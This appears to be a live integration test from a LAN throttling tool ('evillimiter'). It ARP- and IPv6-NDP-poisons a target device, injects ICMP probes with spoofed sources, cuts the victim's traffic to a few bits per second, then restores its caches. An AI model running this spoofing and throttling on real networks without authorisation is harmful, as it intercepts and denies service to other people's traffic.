# ==========================================================================
# 【免责声明】本项目仅限在拥有或已获明确授权的网络和设备上使用。
# 在适用法律允许的最大范围内，安装、使用本软件、本项目源代码或衍生作品所产生的
# 一切风险、损失与后果，均由使用者自行承担，与本项目作者、贡献者、维护者及
# 分发者无关。完整条款见 LICENSE-EULA.txt 与 DISCLAIMER.md。
# ==========================================================================
r"""
Live test: really throttle a host on the local network (Windows).

Steps:
  1. ARP-scan the network for --target; if it is not online, exit with code 3
     (nothing is touched, no spoofing).
  2. Spoof the target (ARP + IPv6 NDP) and relay its traffic in 'pass' mode,
     send a few tiny ICMP echo probes to make sure there is traffic to measure.
  3. Apply the rate limit (default 5 bit/s) to both directions, send the same
     probes, and check that frames reaching our relay are DROPPED (0 forwarded).
  4. Release the limit ('free'), send probes again and check traffic flows
     through the relay again.
  5. Stop poisoning, restore victim's ARP/NDP entries and check that the
     victim's traffic no longer comes to us (restore verified).
  6. Print a JSON-friendly summary (optionally saved with --json PATH).

Run:  python tests\live_limit_test.py --target <authorized-device-ip> --rate 5bit
"""
import argparse
import json
import os
import subprocess
import sys
import time

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), '..'))
sys.path.insert(0, ROOT)

from netaddr import IPNetwork
from scapy.all import Ether, IP, IPv6, ICMP, ICMPv6EchoRequest, conf

import evillimiter.net as netutils
from evillimiter.hosts import HostScanner
from evillimiter.core import WindowsForwarder, ARPSpoofer, WindowsLimiter, Direction
from evillimiter.net import BitRate


def snapshot(fwd):
    return dict(fwd.get_stats())


def delta(a, b):
    return {k: b.get(k, 0) - a.get(k, 0) for k in b}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--target', required=True)
    ap.add_argument('--rate', default='5bit')
    ap.add_argument('--probes', type=int, default=5)
    ap.add_argument('--baseline', type=float, default=5.0)
    ap.add_argument('--hold', type=float, default=10.0)
    ap.add_argument('--release', type=float, default=5.0)
    ap.add_argument('--json', default='')
    args = ap.parse_args()

    iface = netutils.get_default_interface()
    gw = netutils.get_default_gateway()
    mask = netutils.get_default_netmask(iface)
    local_mac = netutils.get_local_mac(iface)
    local_ip = netutils.get_local_ip(iface)
    gw_mac = netutils.get_mac_by_ip(iface, gw)
    bitrate = BitRate.from_rate_string(args.rate)

    summary = {
        'target': args.target,
        'iface': iface,
        'iface_brief': netutils.interface_brief(iface),
        'gateway': gw, 'gateway_mac': gw_mac,
        'local_ip': local_ip, 'local_mac': local_mac,
        'requested_rate': args.rate, 'rate_bps': bitrate.rate,
    }
    print('[env] iface=%s' % netutils.interface_brief(iface))
    print('[env] gateway=%s mac=%s | local ip=%s mac=%s' % (gw, gw_mac, local_ip, local_mac))

    # ------------------------------------------------------------ 1. scan target
    scanner = HostScanner(iface, IPNetwork('{}/{}'.format(gw, mask)))
    found = scanner._sweep_windows([args.target], show_progress=False)
    if not found:
        print('[scan] %s NOT FOUND -> skip live test (offline tests only)' % args.target)
        summary['found'] = False
        if args.json:
            with open(args.json, 'w', encoding='utf-8') as f:
                json.dump(summary, f, ensure_ascii=False, indent=2)
        return 3

    host = found[0]
    summary['found'] = True
    summary['host_mac'] = host.mac
    print('[scan] found %s mac=%s' % (host.ip, host.mac))

    # ------------------------------------------------------------ 2. relay + spoof
    tuning = netutils.forwarder_tuning(iface)
    print('[init] shaper tuning: %s' % tuning)
    fwd = WindowsForwarder(iface, local_mac=local_mac, gateway_mac=gw_mac, local_ip=local_ip, **tuning)
    spoofer = ARPSpoofer(iface, gw, gw_mac, forwarder=fwd)
    limiter = WindowsLimiter(iface, forwarder=fwd)
    print('[init] gateway link-local IPv6: %s' % spoofer.gateway_ll)

    probe_sock = conf.L2socket(iface=iface)

    def send_probes(tag):
        v6ll = None
        for a in sorted(getattr(host, 'v6addrs', ()) or ()):
            if a.lower().startswith('fe80'):
                v6ll = a
                break
        sent = 0
        for i in range(args.probes):
            # (a) ICMP echo request that must be routed by the gateway to the
            #     target (source looks like an internet host) -> exercises the
            #     gateway -> target (download) path if gateway ARP/ND is poisoned,
            #     and the target -> gateway (upload) reply path in any case.
            p = (Ether(src=local_mac, dst=gw_mac) /
                 IP(src='8.8.8.8', dst=host.ip) /
                 ICMP(id=0x1234, seq=i))
            probe_sock.send(bytes(p))
            sent += 1
            # (b) direct ICMP echo request "from the gateway" -> the reply has
            #     to go to the gateway through the poisoned cache -> upload path
            p = (Ether(src=local_mac, dst=host.mac) /
                 IP(src=gw, dst=host.ip) /
                 ICMP(id=0x1235, seq=i))
            probe_sock.send(bytes(p))
            sent += 1
            # (c) IPv6 echo request from the gateway link-local -> reply goes
            #     through the poisoned IPv6 neighbour cache -> IPv6 upload path
            if spoofer.gateway_ll and v6ll:
                p6 = (Ether(src=local_mac, dst=host.mac) /
                      IPv6(src=spoofer.gateway_ll, dst=v6ll) /
                      ICMPv6EchoRequest(id=0x4321, seq=i))
                probe_sock.send(bytes(p6))
                sent += 1
            time.sleep(0.12)
        print('[probes:%s] sent=%d (v6 target=%s)' % (tag, sent, v6ll))
        return sent

    spoofer.start()
    time.sleep(0.2)
    spoofer.add(host)          # start poisoning (policy = pass)
    print('[spoof] poisoning started; victim v6 addrs=%s' % sorted(host.v6addrs))

    phases = {}

    try:
        # ---------------------------------------------------- 3. baseline (pass)
        time.sleep(0.8)
        s0 = snapshot(fwd)
        send_probes('baseline')
        time.sleep(args.baseline)
        s1 = snapshot(fwd)
        d_base = delta(s0, s1)
        phases['baseline_pass'] = d_base
        print('[phase baseline/pass] %s' % json.dumps(d_base))

        # ---------------------------------------------------- 4. limit to N bit/s
        limiter.limit(host, Direction.BOTH, bitrate)
        print('[limit] applied %s (%d bit/s) to %s both directions' % (str(bitrate), bitrate.rate, host.ip))
        time.sleep(0.3)
        s2 = snapshot(fwd)
        send_probes('limit')
        time.sleep(args.hold)
        s3 = snapshot(fwd)
        d_limit = delta(s2, s3)
        phases['limit'] = d_limit
        print('[phase limit/%s] %s' % (args.rate, json.dumps(d_limit)))

        # ---------------------------------------------------- 5. free
        limiter.unlimit(host, Direction.BOTH)
        print('[free] limit released')
        time.sleep(0.3)
        s4 = snapshot(fwd)
        send_probes('free')
        time.sleep(args.release)
        s5 = snapshot(fwd)
        d_free = delta(s4, s5)
        phases['after_free'] = d_free
        print('[phase free] %s' % json.dumps(d_free))

        # ---------------------------------------------------- 6. restore check
        spoofer._running = False       # stop periodic poisoning loop
        time.sleep(0.05)
        for _ in range(3):
            spoofer._restore(host)
            time.sleep(0.05)
        time.sleep(0.3)
        s6 = snapshot(fwd)
        send_probes('restored')
        time.sleep(args.release)
        s7 = snapshot(fwd)
        d_restored = delta(s6, s7)
        phases['after_restore'] = d_restored
        print('[phase restored] %s' % json.dumps(d_restored))

        # sanity: our own connectivity
        ping = subprocess.run(['ping', '-n', '2', '-w', '1000', gw],
                              stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                              creationflags=0x08000000)
        summary['gateway_ping_ok'] = (ping.returncode == 0)

    finally:
        try:
            spoofer.remove(host, restore=True)
        except Exception:
            pass
        try:
            spoofer.stop()
        except Exception:
            pass
        try:
            probe_sock.close()
        except Exception:
            pass

    summary['phases'] = phases

    # ------------------------------------------------------------ verdicts
    v = {}
    v['baseline_traffic_observed'] = phases['baseline_pass'].get('forwarded', 0) > 0
    v['limit_dropped'] = phases['limit'].get('dropped', 0) > 0
    v['limit_forwarded_zero'] = phases['limit'].get('forwarded', 0) == 0
    v['limit_seen'] = phases['limit'].get('seen', 0) > 0
    v['after_free_forwarded'] = phases['after_free'].get('forwarded', 0) > 0
    # after restore the victim must stop sending its traffic to us (up_seen == 0).
    # residual gateway -> us frames may linger until the router refreshes its own
    # ARP/ND cache; they are still relayed to the victim correctly (down_forwarded).
    v['restore_victim_side_clean'] = phases['after_restore'].get('up_seen', 0) == 0
    v['gateway_ping_ok'] = summary.get('gateway_ping_ok', False)
    summary['verdict'] = v

    print('\n=== SUMMARY ===')
    print(json.dumps(summary, ensure_ascii=False, indent=2))

    if args.json:
        with open(args.json, 'w', encoding='utf-8') as f:
            json.dump(summary, f, ensure_ascii=False, indent=2)

    ok = all([
        v['baseline_traffic_observed'],
        v['limit_seen'],
        v['limit_dropped'],
        v['limit_forwarded_zero'],
        v['after_free_forwarded'],
        v['restore_victim_side_clean'],
        v['gateway_ping_ok'],
    ])
    print('RESULT:', 'PASS' if ok else 'CHECK-FAILED')
    return 0 if ok else 1


if __name__ == '__main__':
    sys.exit(main())
